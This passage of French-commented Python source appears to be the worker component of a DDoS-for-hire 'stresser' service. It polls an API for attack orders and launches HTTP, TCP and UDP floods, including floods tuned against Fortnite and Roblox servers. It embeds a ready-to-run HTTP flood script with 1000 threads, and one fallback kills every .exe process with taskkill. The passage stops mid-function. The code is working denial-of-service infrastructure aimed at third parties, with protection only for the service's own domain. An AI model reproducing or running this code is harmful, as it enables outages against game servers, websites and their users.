            print(f"🚫 ATTENTION: Attaque {attack_id} BLOQUÉE - {reason_clean}")
            print(f"🛡️ PROTECTION SERVEUR: Les attaques sur nexus-stresser.fr sont interdites")
            return False
        
        # RÉSOLUTION DNS: Récupérer l'IP du nom de domaine
        try:
            print(f"🔍 Résolution DNS pour: {clean_target}")
            target_ip = socket.gethostbyname(clean_target)
            print(f"✅ IP résolue: {clean_target} -> {target_ip}")
            
            # Vérifier aussi l'IP résolue (protection supplémentaire)
            is_blocked_ip, reason_ip = self.is_target_blocked(target_ip)
            if is_blocked_ip:
                print(f"🚫 ATTENTION: Attaque {attack_id} BLOQUÉE - IP résolue bloquée: {reason_ip}")
                print(f"🛡️ PROTECTION SERVEUR: Les attaques sur nexus-stresser.fr sont interdites")
                return False
        except socket.gaierror as e:
            print(f"❌ Erreur résolution DNS pour {clean_target}: {e}")
            print(f"⚠️ Utilisation du nom de domaine original: {clean_target}")
            target_ip = clean_target
        
        print(f"🎯 Démarrage attaque {attack_id}: {method.upper()} sur {target_ip} (résolue depuis {clean_target}):{port}")
        
        # Ajouter l'attaque aux attaques actives immédiatement
        self.active_attacks[attack_id] = attack_info
        
        # Sélectionner la méthode appropriée
        available_methods = self.executor.list_available_methods()
        
        if method.lower() == 'http':
            # Chercher une méthode HTTP dans les différents langages
            for lang, methods in available_methods.items():
                for method_path in methods:
                    if 'http' in method_path.lower() or 'flood' in method_path.lower():
                        print(f"🚀 Utilisation de {method_path} ({lang})")
                        
                        # Lancer l'attaque dans un thread séparé pour ne pas bloquer la vérification API
                        attack_thread = threading.Thread(
                            target=self._execute_attack_in_thread,
                            args=(method_path, target, port, duration, attack_id),
                            daemon=True
                        )
                        attack_thread.start()
                        
                        print(f"✅ Attaque {attack_id} lancée en arrière-plan - Vérification API continue")
                        return True
            
            # Si aucune méthode trouvée, utiliser la méthode par défaut
            print("⚠️ Aucune méthode HTTP trouvée, utilisation de la méthode par défaut")
            attack_thread = threading.Thread(
                target=self._execute_default_http_attack_in_thread,
                args=(target, port, duration, attack_id),
                daemon=True
            )
            attack_thread.start()
            return True
            
        elif method.lower() in ['tcp', 'udp']:
            # PRIORITÉ 1: Pour UDP, utiliser udp_flood_go.go par défaut (méthode UDP standard)
            if method.lower() == 'udp':
                udp_standard_method = None
                for lang, methods in available_methods.items():
                    for method_path in methods:
                        if 'udp_flood_go' in method_path.lower() and 'fortnite' not in method_path.lower():
                            udp_standard_method = method_path
                            print(f"🚀 MÉTHODE UDP STANDARD DÉTECTÉE: {method_path} ({lang})")
                            break
                    if udp_standard_method:
                        break
                
                if udp_standard_method:
                    print(f"🚀 LANCEMENT MÉTHODE UDP STANDARD: {udp_standard_method}")
                    print(f"📡 Attaque UDP standard sur {target_ip}:{port}")
                    
                    # Lancer l'attaque UDP standard dans un thread séparé
                    attack_thread = threading.Thread(
                        target=self._execute_attack_in_thread,
                        args=(udp_standard_method, target, port, duration, attack_id),
                        daemon=True
                    )
                    attack_thread.start()
                    
                    print(f"✅ Attaque UDP standard {attack_id} lancée en arrière-plan - Vérification API continue")
                    return True
                else:
                    print(f"⚠️ Méthode UDP standard (udp_flood_go.go) non trouvée")
                    del self.active_attacks[attack_id]
                    return False
            
            # PRIORITÉ 2: Pour TCP, chercher des méthodes TCP génériques
            elif method.lower() == 'tcp':
                tcp_method = None
                for lang, methods in available_methods.items():
                    for method_path in methods:
                        if 'tcp' in method_path.lower() and 'fortnite' not in method_path.lower() and 'roblox' not in method_path.lower():
                            tcp_method = method_path
                            print(f"🚀 MÉTHODE TCP DÉTECTÉE: {method_path} ({lang})")
                            break
                    if tcp_method:
                        break
                
                if tcp_method:
                    print(f"🚀 LANCEMENT MÉTHODE TCP: {tcp_method}")
                    print(f"📡 Attaque TCP sur {target_ip}:{port}")
                    
                    # Lancer l'attaque TCP dans un thread séparé
                    attack_thread = threading.Thread(
                        target=self._execute_attack_in_thread,
                        args=(tcp_method, target, port, duration, attack_id),
                        daemon=True
                    )
                    attack_thread.start()
                    
                    print(f"✅ Attaque TCP {attack_id} lancée en arrière-plan - Vérification API continue")
                    return True
                else:
                    print(f"⚠️ Aucune méthode TCP trouvée")
                    del self.active_attacks[attack_id]
                    return False
            
            print(f"⚠️ Aucune méthode {method.upper()} trouvée")
            del self.active_attacks[attack_id]
            return False
        
        elif method.lower() == 'fortnite':
            # MÉTHODE FORTNITE SPÉCIALE: Mapper automatiquement vers udp_fortnite.go
            print(f"🎮 ATTAQUE FORTNITE DÉTECTÉE - MAPPING AUTOMATIQUE VERS UDP_FORTNITE")
            
            # Chercher la méthode udp_fortnite
            fortnite_method = None
            for lang, methods in available_methods.items():
                for method_path in methods:
                    if 'udp_fortnite' in method_path.lower():
                        fortnite_method = method_path
                        print(f"🎮 MÉTHODE FORTNITE TROUVÉE: {method_path} ({lang})")
                        break
                if fortnite_method:
                    break
            
            if fortnite_method:
                print(f"🚀 LANCEMENT MÉTHODE FORTNITE UDP SPÉCIALISÉE")
                print(f"🎮 Attaque Fortnite sur {target_ip}:{port} avec méthode spécialisée")
                
                # Lancer l'attaque Fortnite dans un thread séparé
                attack_thread = threading.Thread(
                    target=self._execute_attack_in_thread,
                    args=(fortnite_method, target, port, duration, attack_id),
                    daemon=True
                )
                attack_thread.start()
                
                print(f"✅ Attaque Fortnite {attack_id} lancée en arrière-plan - Vérification API continue")
                return True
            else:
                print(f"❌ Méthode udp_fortnite.go non trouvée pour l'attaque Fortnite")
                print(f"💡 Assurez-vous que le fichier udp_fortnite.go est présent dans le dossier methods/")
                del self.active_attacks[attack_id]
                return False
        
        elif method.lower() == 'roblox':
            # MÉTHODE ROBOX SPÉCIALE: Mapper automatiquement vers udp_roblox.go
            print(f"🎮 ATTAQUE ROBOX DÉTECTÉE - MAPPING AUTOMATIQUE VERS UDP_ROBOX")
            
            # Chercher la méthode udp_roblox
            roblox_method = None
            for lang, methods in available_methods.items():
                for method_path in methods:
                    if 'udp_roblox' in method_path.lower():
                        roblox_method = method_path
                        print(f"🎮 MÉTHODE ROBOX TROUVÉE: {method_path} ({lang})")
                        break
                if roblox_method:
                    break
            
            if roblox_method:
                print(f"🚀 LANCEMENT MÉTHODE ROBOX UDP SPÉCIALISÉE")
                print(f"🎮 Attaque Roblox sur {target_ip}:{port} avec méthode spécialisée")
                
                # Lancer l'attaque Roblox dans un thread séparé
                attack_thread = threading.Thread(
                    target=self._execute_attack_in_thread,
                    args=(roblox_method, target, port, duration, attack_id),
                    daemon=True
                )
                attack_thread.start()
                
                print(f"✅ Attaque Roblox {attack_id} lancée en arrière-plan - Vérification API continue")
                return True
            else:
                print(f"❌ Méthode udp_roblox.go non trouvée pour l'attaque Roblox")
                print(f"💡 Assurez-vous que le fichier udp_roblox.go est présent dans le dossier methods/")
                del self.active_attacks[attack_id]
                return False
        
        else:
            print(f"❌ Méthode {method} non supportée")
            del self.active_attacks[attack_id]
            return False
    
    def _execute_attack_in_thread(self, method_path: str, target: str, port: int, duration: int, attack_id: str):
        """Exécute une attaque dans un thread séparé avec VÉRIFICATION API CONTINUE EN PARALLÈLE"""
        try:
            print(f"🔥 Exécution de l'attaque {attack_id} en arrière-plan...")
            print(f"📁 Méthode: {method_path}")
            print(f"🎯 Target: {target}:{port}")
            print(f"⏱️  Durée: {duration} secondes")
            print(f"🔄 VÉRIFICATION API CONTINUE EN PARALLÈLE PENDANT L'ATTAQUE")
            
            # RÉSOLUTION DNS: Récupérer l'IP du nom de domaine
            clean_target = target
            if clean_target.startswith('http://'):
                clean_target = clean_target.replace('http://', '')
            elif clean_target.startswith('https://'):
                clean_target = clean_target.replace('https://', '')
            
            try:
                target_ip = socket.gethostbyname(clean_target)
                print(f"🔍 IP résolue pour l'attaque: {clean_target} -> {target_ip}")
            except socket.gaierror:
                target_ip = clean_target
                print(f"⚠️ Utilisation du nom de domaine original: {clean_target}")
            
            # Lancer l'attaque et capturer le processus
            process = self.executor.execute_method_with_process(method_path, target_ip, port, duration)
            
            if process:
                # Stocker le processus pour pouvoir l'arrêter plus tard
                self.attack_processes[attack_id] = process
                print(f"🔧 Processus d'attaque {attack_id} enregistré pour arrêt automatique (PID: {process.pid})")
                
                # DÉMARRER LA VÉRIFICATION API EN PARALLÈLE DANS UN THREAD SÉPARÉ
                print(f"🔄 DÉMARRAGE VÉRIFICATION API EN PARALLÈLE - Thread séparé...")
                
                def api_monitor_thread():
                    """Thread de surveillance API en parallèle avec l'attaque"""
                    check_interval = 1  # Vérifier l'API toutes les 1 seconde
                    print(f"📡 THREAD SURVEILLANCE API {attack_id} DÉMARRÉ - Vérification toutes les {check_interval}s")
                    
                    while process.poll() is None:  # Tant que le processus est actif
                        try:
                            # Vérifier si l'attaque est toujours active sur l'API
                            current_attacks = self.get_attack_list()
                            current_attack_ids = {attack['id'] for attack in current_attacks}
                            
                            # Si l'attaque n'est plus dans l'API, l'arrêter de force
                            if attack_id not in current_attack_ids:
                                print(f"🛑 ATTAQUE {attack_id} ARRÊTÉE SUR L'API - ARRÊT FORCÉ IMMÉDIAT")
                                
                                # Vérifier si c'est une attaque Fortnite ou Roblox
                                attack_info = self.active_attacks.get(attack_id, {})
                                is_fortnite = attack_info.get('method', '').upper() == 'FORTNITE'
                                is_roblox = attack_info.get('method', '').upper() == 'ROBLOX'
                                
                                if is_fortnite:
                                    print(f"🎮 ATTAQUE FORTNITE {attack_id} - TUAGE IMMÉDIAT DES PROCESSUS")
                                    self._force_stop_fortnite_processes()
                                elif is_roblox:
                                    print(f"🎮 ATTAQUE ROBOX {attack_id} - TUAGE IMMÉDIAT DES PROCESSUS")
                                    self._force_stop_roblox_processes()
                                
                                # Arrêt forcé immédiat
                                self._force_stop_attack_immediate(attack_id)
                                return  # Sortir du thread de surveillance
                            
                            # Attendre avant la prochaine vérification
                            time.sleep(check_interval)
                            
                        except Exception as e:
                            print(f"⚠️ Erreur vérification API surveillance {attack_id}: {e}")
                            time.sleep(check_interval)
                            continue
                    
                    print(f"📡 THREAD SURVEILLANCE API {attack_id} TERMINÉ - Processus arrêté")
                
                # Démarrer le thread de surveillance API en parallèle
                api_thread = threading.Thread(target=api_monitor_thread, daemon=True)
                api_thread.start()
                print(f"✅ Thread surveillance API {attack_id} démarré en parallèle")
                
                # Attendre la fin de l'attaque (maintenant avec surveillance API en parallèle)
                print(f"⏳ Attente de la fin de l'attaque {attack_id} (surveillance API active)...")
                process.wait()
                
                # Si on arrive ici, l'attaque s'est terminée naturellement
                print(f"✅ Attaque {attack_id} terminée naturellement")
                
                # Nettoyer le processus et les fichiers temporaires
                if attack_id in self.attack_processes:
                    process = self.attack_processes[attack_id]
                    if hasattr(process, 'temp_files'):
                        for temp_file in process.temp_files:
                            try:
                                if os.path.exists(temp_file):
                                    os.remove(temp_file)
                                    print(f"🗑️ Fichier temporaire supprimé: {temp_file}")
                            except Exception as e:
                                print(f"⚠️ Erreur suppression fichier {temp_file}: {e}")
                    del self.attack_processes[attack_id]
                
            else:
                print(f"❌ Attaque {attack_id} a échoué - Aucun processus retourné")
                if attack_id in self.active_attacks:
                    del self.active_attacks[attack_id]
                
        except Exception as e:
            print(f"❌ Erreur dans l'attaque {attack_id}: {e}")
            import traceback
            print(f"📋 Traceback complet:")
            traceback.print_exc()
            if attack_id in self.active_attacks:
                del self.active_attacks[attack_id]
    
    def _execute_default_http_attack_in_thread(self, target: str, port: int, duration: int, attack_id: str):
        """Exécute l'attaque HTTP par défaut dans un thread séparé avec VÉRIFICATION API CONTINUE EN PARALLÈLE"""
        try:
            print(f"🔥 Exécution de l'attaque HTTP par défaut {attack_id} en arrière-plan...")
            print(f"🔄 VÉRIFICATION API CONTINUE EN PARALLÈLE PENDANT L'ATTAQUE HTTP")
            
            # DÉMARRER LA VÉRIFICATION API EN PARALLÈLE DANS UN THREAD SÉPARÉ
            print(f"🔄 DÉMARRAGE VÉRIFICATION API EN PARALLÈLE - Thread séparé...")
            
            def api_monitor_http_thread():
                """Thread de surveillance API en parallèle avec l'attaque HTTP"""
                check_interval = 1  # Vérifier l'API toutes les 1 seconde
                print(f"📡 THREAD SURVEILLANCE API HTTP {attack_id} DÉMARRÉ - Vérification toutes les {check_interval}s")
                
                start_time = time.time()
                while time.time() - start_time < duration:  # Pendant la durée de l'attaque
                    try:
                        # Vérifier si l'attaque est toujours active sur l'API
                        current_attacks = self.get_attack_list()
                        current_attack_ids = {attack['id'] for attack in current_attacks}
                        
                        # Si l'attaque n'est plus dans l'API, l'arrêter de force
                        if attack_id not in current_attack_ids:
                            print(f"🛑 ATTAQUE HTTP {attack_id} ARRÊTÉE SUR L'API - ARRÊT FORCÉ IMMÉDIAT")
                            
                            # Vérifier si c'est une attaque Roblox pour arrêt forcé immédiat
                            attack_info = self.active_attacks.get(attack_id, {})
                            is_roblox = attack_info.get('method', '').upper() == 'ROBLOX'
                            
                            if is_roblox:
                                print(f"🎮 ATTAQUE ROBOX HTTP {attack_id} - TUAGE IMMÉDIAT DES PROCESSUS")
                                # Arrêt forcé immédiat des processus Roblox
                                self._force_stop_roblox_processes()
                            
                            # Arrêt forcé immédiat
                            self._force_stop_attack_immediate(attack_id)
                            return  # Sortir du thread de surveillance
                        
                        # Attendre avant la prochaine vérification
                        time.sleep(check_interval)
                        
                    except Exception as e:
                        print(f"⚠️ Erreur vérification API surveillance HTTP {attack_id}: {e}")
                        time.sleep(check_interval)
                        continue
                
                print(f"📡 THREAD SURVEILLANCE API HTTP {attack_id} TERMINÉ - Durée écoulée")
            
            # Démarrer le thread de surveillance API en parallèle
            api_thread = threading.Thread(target=api_monitor_http_thread, daemon=True)
            api_thread.start()
            print(f"✅ Thread surveillance API HTTP {attack_id} démarré en parallèle")
            
            # Exécuter l'attaque HTTP par défaut
            print(f"🔥 Exécution attaque HTTP {attack_id} (surveillance API active)...")
            success = self.execute_default_http_attack(target, port, duration)
            
            if success:
                print(f"✅ Attaque HTTP par défaut {attack_id} terminée avec succès")
            else:
                print(f"❌ Attaque HTTP par défaut {attack_id} a échoué")
                
        except Exception as e:
            print(f"❌ Erreur dans l'attaque par défaut {attack_id}: {e}")
            if attack_id in self.active_attacks:
                del self.active_attacks[attack_id]
    
    def check_attack_status(self, attack_id: str) -> bool:
        """Vérifie si une attaque est toujours active"""
        return attack_id in self.active_attacks
    
    def get_active_attacks_count(self) -> int:
        """Retourne le nombre d'attaques actives"""
        return len(self.active_attacks)
    
    def force_stop_all_attacks(self):
        """Force l'arrêt de toutes les attaques actives de manière agressive"""
        print("🛑 ARRÊT FORCÉ IMMÉDIAT de toutes les attaques...")
        
        # Arrêter toutes les attaques actives
        if self.active_attacks:
            print(f"🛑 Arrêt de {len(self.active_attacks)} attaque(s) active(s)...")
            for attack_id in list(self.active_attacks.keys()):
                try:
                    self.stop_attack(attack_id)
                except Exception as e:
                    print(f"⚠️ Erreur lors de l'arrêt de l'attaque {attack_id}: {e}")
                    # Forcer la suppression même en cas d'erreur
                    if attack_id in self.active_attacks:
                        del self.active_attacks[attack_id]
        
        # Arrêter tous les processus d'attaque de manière agressive
        if self.attack_processes:
            print(f"🛑 Arrêt forcé de {len(self.attack_processes)} processus d'attaque...")
            for attack_id, process in list(self.attack_processes.items()):
                try:
                    print(f"🔧 Arrêt forcé du processus {attack_id} (PID: {process.pid})")
                    
                    # Arrêt immédiat et forcé
                    if process.poll() is None:  # Si le processus est encore en cours
                        try:
                            process.terminate()  # Signal d'arrêt gracieux
                            process.wait(timeout=2)  # Attendre 2 secondes max
                        except subprocess.TimeoutExpired:
                            print(f"⚠️ Processus {attack_id} ne répond pas, arrêt forcé immédiat")
                            process.kill()  # Arrêt forcé immédiat
                            try:
                                process.wait(timeout=1)
                            except subprocess.TimeoutExpired:
                                print(f"⚠️ Impossible d'arrêter le processus {attack_id}, continuation...")
                    
                    # Nettoyer les fichiers temporaires
                    if hasattr(process, 'temp_files'):
                        for temp_file in process.temp_files:
                            try:
                                if os.path.exists(temp_file):
                                    os.remove(temp_file)
                                    print(f"🗑️ Fichier temporaire supprimé: {temp_file}")
                            except Exception as e:
                                print(f"⚠️ Erreur suppression fichier {temp_file}: {e}")
                    
                    print(f"✅ Processus {attack_id} arrêté de force")
                    
                except Exception as e:
                    print(f"⚠️ Erreur lors de l'arrêt forcé du processus {attack_id}: {e}")
                    # Continuer avec les autres processus
                
                finally:
                    # Toujours nettoyer la référence
                    if attack_id in self.attack_processes:
                        del self.attack_processes[attack_id]
        
        # ARRÊT FORCÉ IMMÉDIAT DE TOUS LES PROCESSUS GO FORTNITE
        print("🎮 ARRÊT FORCÉ IMMÉDIAT DES PROCESSUS FORTNITE GO...")
        try:
            import psutil
            for proc in psutil.process_iter(['pid', 'name', 'cmdline']):
                try:
                    cmdline = proc.info['cmdline']
                    if cmdline and any('fortnite' in arg.lower() for arg in cmdline):
                        print(f"🛑 ARRÊT FORCÉ PROCESSUS FORTNITE (PID: {proc.info['pid']})")
                        proc.kill()
                        print(f"✅ Processus Fortnite {proc.info['pid']} arrêté de force")
                except (psutil.NoSuchProcess, psutil.AccessDenied):
                    continue
        except ImportError:
            print("⚠️ psutil non disponible, arrêt manuel des processus Fortnite")
            try:
                # Arrêt manuel avec taskkill pour Windows
                import subprocess
                result = subprocess.run(['taskkill', '/f', '/im', '*.exe'], 
                                     capture_output=True, text=True, timeout=10)
                if result.returncode == 0:
                    print("✅ Tous les processus .exe arrêtés (taskkill)")
                else:
                    print("⚠️ Erreur taskkill, arrêt manuel")
            except Exception as e:
                print(f"⚠️ Erreur arrêt manuel: {e}")
        except Exception as e:
            print(f"⚠️ Erreur arrêt processus Fortnite: {e}")
        
        # Vider complètement les listes
        self.active_attacks.clear()
        self.attack_processes.clear()
        
        print("✅ TOUTES les attaques ont été arrêtées de force et nettoyées")
        print("🛡️ Système sécurisé - Aucune attaque active restante")
        print("🎮 Processus Fortnite Go arrêtés de force")
    
    def execute_default_http_attack(self, target: str, port: int, duration: int) -> bool:
        """Méthode HTTP par défaut si aucune méthode personnalisée n'est trouvée"""
        try:
            print(f"🔥 Attaque HTTP par défaut sur {target}:{port}")
            
            # Créer un script HTTP simple
            script = f'''
import requests
import time
import threading
from concurrent.futures import ThreadPoolExecutor

def send_request():
    try:
        response = requests.get(f"http://{target}:{port}/", timeout=1)
        return True
    except:
        return False

def attack():
    start_time = time.time()
    request_count = 0
    
    with ThreadPoolExecutor(max_workers=1000) as executor:
        while time.time() - start_time < {duration}:
            futures = [executor.submit(send_request) for _ in range(100)]
            for future in futures:
                try:
                    if future.result():
                        request_count += 1
                except:
                    pass
            
            if request_count % 1000 == 0:
                print(f"📊 Requêtes envoyées: {{request_count}}")
    
    print(f"✅ Attaque terminée: {{request_count}} requêtes")

attack()
'''
            
            # Exécuter le script
            result = subprocess.run([sys.executable, '-c', script], 
                                  capture_output=True, text=True, timeout=duration + 10)
            
            return result.returncode == 0
            
        except Exception as e:
            print(f"❌ Erreur attaque par défaut: {e}")
            return False
    
    def update_attacks(self):
        """Vérification API en parallèle avec les attaques en cours - DÉTECTION IMMÉDIATE DES ARRÊTS"""
        try:
            current_attacks = self.get_attack_list()
            current_attack_ids = {attack['id'] for attack in current_attacks}
            
            print(f"🔍 Vérification API: {len(current_attacks)} attaques trouvées")
            
            # Vérifier les nouvelles attaques
            new_attacks_found = 0
            blocked_attacks = 0
            for attack in current_attacks:
                try:
                    if attack['id'] not in self.active_attacks and attack['status'] == 'running':
                        print(f"🚀 NOUVELLE ATTAQUE DÉTECTÉE: {attack['method'].upper()} sur {attack['target']}")
                        print(f"📋 Détails: ID {attack['id']}, Port {attack['port']}, Durée {attack['duration_secondes']}s")
                        
                        # Vérifier si la cible est bloquée AVANT de lancer
                        is_blocked, reason = self.is_target_blocked(attack['target'])
                        if is_blocked:
                            print(f"🚫 ATTENTION: Attaque {attack['id']} BLOQUÉE - {reason}")
                            print(f"🛡️ PROTECTION SERVEUR: Cette attaque ne sera pas lancée")
                            blocked_attacks += 1
                            continue
                        
                        if self.start_attack(attack):
                            print(f"✅ Attaque {attack['id']} lancée avec succès !")
                            new_attacks_found += 1
                        else:
                            print(f"❌ Erreur lors du lancement de l'attaque {attack['id']}")
                        
                except Exception as e:
                    print(f"⚠️ Erreur lors du démarrage de l'attaque {attack.get('id', 'N/A')}: {e}")
                    continue
            
            # Vérifier les attaques terminées - ARRÊT FORCÉ IMMÉDIAT
            stopped_attacks = 0
            for attack_id in list(self.active_attacks.keys()):
                try:
                    if attack_id not in current_attack_ids:
                        print(f"🛑 ATTAQUE {attack_id} TERMINÉE SUR L'API - ARRÊT FORCÉ IMMÉDIAT")
                        
                        # Vérifier si c'est une attaque Fortnite ou Roblox pour arrêt forcé immédiat
                        attack_info = self.active_attacks[attack_id]
                        is_fortnite = attack_info.get('method', '').upper() == 'FORTNITE'
                        is_roblox = attack_info.get('method', '').upper() == 'ROBLOX'
                        
                        if is_fortnite:
                            print(f"🎮 ATTAQUE FORTNITE {attack_id} - TUAGE IMMÉDIAT DES PROCESSUS")
                            # Arrêt forcé immédiat des processus Fortnite
                            self._force_stop_fortnite_processes()
                        elif is_roblox:
                            print(f"🎮 ATTAQUE ROBOX {attack_id} - TUAGE IMMÉDIAT DES PROCESSUS")
                            # Arrêt forcé immédiat des processus Roblox
                            self._force_stop_roblox_processes()
                        
                        # Arrêt forcé immédiat de l'attaque
                        self._force_stop_attack_immediate(attack_id)
                        stopped_attacks += 1
                        
                except Exception as e:
                    print(f"⚠️ Erreur lors de l'arrêt forcé de l'attaque {attack_id}: {e}")
                    # Forcer la suppression même en cas d'erreur
                    if attack_id in self.active_attacks:
                        del self.active_attacks[attack_id]
                    continue
            
            # Résumé de la vérification
            if new_attacks_found > 0 or stopped_attacks > 0 or blocked_attacks > 0:
                summary = f"📊 Résumé vérification: {new_attacks_found} nouvelle(s) attaque(s)"
                if stopped_attacks > 0:
                    summary += f", {stopped_attacks} attaque(s) arrêtée(s)"
                if blocked_attacks > 0:
                    summary += f", {blocked_attacks} attaque(s) bloquée(s) (protection serveur)"
                print(summary)
            else:
                print(f"📡 Surveillance API continue - {len(self.active_attacks)} attaque(s) en cours")
                    
        except Exception as e:
            print(f"⚠️ Erreur dans update_attacks: {e}")
            return
    
    def stop_attack(self, attack_id):
        """Arrête une attaque spécifique exactement comme attack_executor.py"""
        if attack_id in self.active_attacks:
            print(f"🛑 Arrêt de l'attaque {attack_id}")
            
            # Vérifier si c'est une attaque Fortnite ou Roblox
            attack_info = self.active_attacks[attack_id]
            is_fortnite = attack_info.get('method', '').upper() == 'FORTNITE'
            is_roblox = attack_info.get('method', '').upper() == 'ROBLOX'
            
            if is_fortnite:
                print(f"🎮 ATTAQUE FORTNITE DÉTECTÉE - ARRÊT IMMÉDIAT FORCÉ")
                # Arrêt forcé immédiat des processus Fortnite
                self._force_stop_fortnite_processes()
            elif is_roblox:
                print(f"🎮 ATTAQUE ROBOX DÉTECTÉE - ARRÊT IMMÉDIAT FORCÉ")
                # Arrêt forcé immédiat des processus Roblox
                self._force_stop_roblox_processes()
            
            # Arrêter le processus d'attaque s'il existe
            if attack_id in self.attack_processes:
                process = self.attack_processes[attack_id]
                try:
                    print(f"🔧 Arrêt du processus d'attaque {attack_id} (PID: {process.pid})")
                    
                    # Arrêter le processus et ses enfants
                    if hasattr(process, 'terminate'):
                        process.terminate()
                        print(f"✅ Signal d'arrêt envoyé au processus {attack_id}")
                        
                        # Attendre un peu puis forcer l'arrêt si nécessaire
                        try:
                            process.wait(timeout=5)
                        except subprocess.TimeoutExpired:
                            print(f"⚠️ Processus {attack_id} ne répond pas, arrêt forcé")
                            process.kill()
                            process.wait()
                    
                    # Nettoyer les fichiers temporaires
                    if hasattr(process, 'temp_files'):
                        for temp_file in process.temp_files:
                            try:
                                if os.path.exists(temp_file):
                                    os.remove(temp_file)
                                    print(f"🗑️ Fichier temporaire supprimé: {temp_file}")
                            except Exception as e:
                                print(f"⚠️ Erreur suppression fichier {temp_file}: {e}")
                    
                    # Nettoyer le processus
                    del self.attack_processes[attack_id]
                    print(f"✅ Processus d'attaque {attack_id} arrêté")
                    
                except Exception as e:
                    print(f"⚠️ Erreur lors de l'arrêt du processus {attack_id}: {e}")
            
            # Retirer l'attaque des actives
            del self.active_attacks[attack_id]
            
            print(f"✅ Attaque {attack_id} arrêtée: {attack_info['method'].upper()} sur {attack_info['target']}")
            return True
        return False
    
    def _force_stop_fortnite_processes(self):
        """ARRÊT FORCÉ IMMÉDIAT ET AGRESSIF de tous les processus Fortnite Go"""
        print("🎮 ARRÊT FORCÉ IMMÉDIAT ET AGRESSIF DES PROCESSUS FORTNITE GO...")
        print("💀 TUAGE IMMÉDIAT SANS ATTENDRE - DESTRUCTION TOTALE")
        
        fortnite_killed = 0
        
        # MÉTHODE 1: TUAGE DIRECT AVEC TASKKILL /F (PLUS AGRESSIF)
        print("🔪 TUAGE DIRECT AVEC TASKKILL /F - MÉTHODE LA PLUS AGRESSIVE...")
        try:
            # Tuer spécifiquement tous les processus avec 'fortnite' dans le nom
            result = subprocess.run(['taskkill', '/F', '/IM', '*fortnite*'], 
                                 capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                print("✅ Processus Fortnite tués avec taskkill /F")
                fortnite_killed += 1
            else:
                print("⚠️ Aucun processus Fortnite trouvé avec *fortnite*")
                
            # Tuer UNIQUEMENT les processus liés à l'attaque, PAS tous les .exe
            attack_processes = ['udp_fortnite*', 'go.exe', 'fortnite_method*']
            for proc_type in attack_processes:
                try:
                    result = subprocess.run(['taskkill', '/F', '/IM', proc_type], 
                                         capture_output=True, text=True, timeout=5)
                    if result.returncode == 0:
                        print(f"✅ Processus {proc_type} tués (destruction ciblée)")
                        fortnite_killed += 1
                except Exception as e:
                    print(f"⚠️ Erreur tuer {proc_type}: {e}")
                
        except Exception as e:
            print(f"⚠️ Erreur taskkill ciblé: {e}")
        
        # MÉTHODE 2: TUAGE PAR PID AVEC TASKKILL /F /PID
        print("🔪 TUAGE PAR PID AVEC TASKKILL /F - MÉTHODE CIBLÉE...")
        try:
            # Lister tous les processus et tuer ceux qui ressemblent à Fortnite
            result = subprocess.run(['tasklist', '/FO', 'CSV'], 
                                 capture_output=True, text=True, shell=True, timeout=10)
            if result.returncode == 0:
                lines = result.stdout.split('\n')
                for line in lines:
                    if line.strip() and ',' in line:
                        try:
                            parts = line.split(',')
                            if len(parts) >= 2:
                                proc_name = parts[0].strip('"').lower()
                                proc_pid = parts[1].strip('"')
                                
                                # Critères de recherche ciblés - UNIQUEMENT les processus d'attaque Go
                                if any(keyword in proc_name for keyword in ['fortnite', 'udp_fortnite', 'go.exe', 'fortnite_method']):
                                    # VÉRIFICATION DE SÉCURITÉ: Ne pas tuer les processus Python critiques
                                    if 'python.exe' in proc_name:
                                        # Vérifier si c'est un processus critique à protéger
                                        try:
                                            # Obtenir la ligne de commande pour identifier le script
                                            cmd_result = subprocess.run(['wmic', 'process', 'where', f'ProcessId={proc_pid}', 'get', 'CommandLine', '/format:csv'], 
                                                                       capture_output=True, text=True, timeout=5)
                                            if cmd_result.returncode == 0:
                                                cmd_line = cmd_result.stdout.lower()
                                                # PROTÉGER les processus critiques
                                                if any(protected in cmd_line for protected in ['auto_updater.py', 'main_controller.py']):
                                                    print(f"🛡️ PROCESSUS CRITIQUE PROTÉGÉ: {proc_name} (PID: {proc_pid}) - NE PAS TUER")
                                                    continue
                                        except:
                                            pass  # En cas d'erreur, continuer normalement
                                    
                                    print(f"💀 TUAGE CIBLÉ: {proc_name} (PID: {proc_pid})")
                                    try:
                                        subprocess.run(['taskkill', '/F', '/PID', proc_pid], 
                                                     capture_output=True, text=True, timeout=3)
                                        print(f"✅ Processus {proc_name} (PID: {proc_pid}) TUÉ CIBLÉ")
                                        fortnite_killed += 1
                                    except Exception as e:
                                        print(f"⚠️ Erreur tuer PID {proc_pid}: {e}")
                        except Exception as e:
                            continue
                            
        except Exception as e:
            print(f"⚠️ Erreur recherche par PID: {e}")
        
        # MÉTHODE 3: TUAGE FINAL AVEC TASKKILL /F /IM (DESTRUCTION CIBLÉE)
        print("🔪 TUAGE FINAL - DESTRUCTION CIBLÉE DES PROCESSUS SUSPECTS...")
        try:
            # Tuer UNIQUEMENT les processus liés à l'attaque, PAS tous les .exe
            suspect_processes = ['fortnite*', 'udp_fortnite*', 'go.exe', 'fortnite_method*']
            for process_type in suspect_processes:
                try:
                    result = subprocess.run(['taskkill', '/F', '/IM', process_type], 
                                         capture_output=True, text=True, timeout=3)
                    if result.returncode == 0:
                        print(f"✅ Processus {process_type} tués (destruction ciblée)")
                        fortnite_killed += 1
                except Exception as e:
                    print(f"⚠️ Erreur tuer {process_type}: {e}")
                    
        except Exception as e:
            print(f"⚠️ Erreur destruction ciblée: {e}")
        
        # MÉTHODE 4: VÉRIFICATION FINALE ET NETTOYAGE
        print("🔪 VÉRIFICATION FINALE - NETTOYAGE DES PROCESSUS RESTANTS...")
        try:
            # Vérifier qu'aucun processus Fortnite ne reste
            result = subprocess.run(['tasklist'], capture_output=True, text=True, shell=True, timeout=10)
            if result.returncode == 0:
                lines = result.stdout.split('\n')
                remaining_fortnite = 0
                for line in lines:
                    if any(keyword in line.lower() for keyword in ['fortnite', 'udp_fortnite', 'method']):
                        remaining_fortnite += 1
                        print(f"⚠️ PROCESSUS FORTNITE RESTANT: {line.strip()}")
                
                if remaining_fortnite == 0:
                    print("✅ AUCUN PROCESSUS FORTNITE RESTANT - DESTRUCTION CIBLÉE RÉUSSIE")
                else:
                    print(f"⚠️ {remaining_fortnite} processus Fortnite restants - TUAGE FINAL CIBLÉ...")
                    # Dernier recours: tuer UNIQUEMENT les processus Fortnite, PAS tous les .exe
                    try:
                        # Tuer spécifiquement les processus Fortnite, pas tous les .exe
